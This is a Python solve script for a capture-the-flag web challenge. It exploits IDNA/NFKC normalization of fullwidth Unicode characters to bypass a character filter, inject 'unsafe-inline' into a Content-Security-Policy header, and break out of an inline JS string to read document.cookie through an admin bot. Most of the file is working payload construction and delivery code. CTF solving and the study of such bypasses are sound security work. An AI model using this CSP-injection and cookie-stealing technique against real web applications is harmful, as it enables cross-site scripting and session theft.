#!/usr/bin/env python3
"""
ForbiddenScriptRitual - CSP injection via IDNA normalization

The app injects a URL hostname into both the CSP header and inline JS.
Forbidden chars (";'<>, etc.) are checked on the raw input, but the hostname
goes through .encode('idna') which NFKC-normalizes fullwidth Unicode chars
to their ASCII equivalents, bypassing the filter.

Key fullwidth chars:
  U+FF1B (；) -> ; (CSP directive separator)
  U+FF07 (＇) -> ' (CSP keyword quotes)
  U+FF02 (＂) -> " (JS string break)

This lets us:
1. Inject script-src 'unsafe-inline' into the CSP (overrides script-src 'self')
2. Break out of the JS string and execute console.log(document.cookie)
3. The bot's console output is sent back to us, leaking the flag cookie
"""

import socket
import sys
from urllib.parse import quote

# Remote target
HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 4000

# Build the IDNA-injection hostname using fullwidth Unicode chars
# After IDNA encoding this becomes:
#   x;script-src 'unsafe-inline' ;a=";console.log(document.cookie);b="
# CSP gets clean script-src 'unsafe-inline' directive (first wins over 'self')
# HTML JS string breaks and console.log(document.cookie) executes
hostname = (
    "x\uff1bscript-src \uff07unsafe-inline\uff07 "  # ;script-src 'unsafe-inline'
    "\uff1ba=\uff02"                                  # ;a="  (breaks JS string)
    "\uff1bconsole"                                   # ;console
    ".log(document"                                   # .log(document  (dot = IDNA label sep)
    ".cookie)"                                        # .cookie)
    "\uff1bb=\uff02"                                  # ;b="  (absorbs trailing quote)
)

domain_url = f"http://{hostname}"
bot_url = f"http://ritual-app:5000/?domain={quote(domain_url)}"

print(f"[*] Connecting to {HOST}:{PORT}")
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))
s.settimeout(20)

# Read banner
data = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
        if data.count(b"==========") >= 2:
            break
except socket.timeout:
    pass
print(data.decode(errors='replace'))

# Send exploit URL
print(f"[*] Sending: {bot_url}")
s.sendall((bot_url + "\n").encode())

# Read response and look for flag
data = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass

output = data.decode(errors='replace')
print(output)

# Extract flag
import re
flags = re.findall(r'MCTF\{[^}]+\}', output)
if flags:
    flag = flags[0]
    print(f"\n[+] FLAG: {flag}")
    with open("flag.txt", "w") as f:
        f.write(flag + "\n")
else:
    print("\n[-] No flag found in output")

s.close()
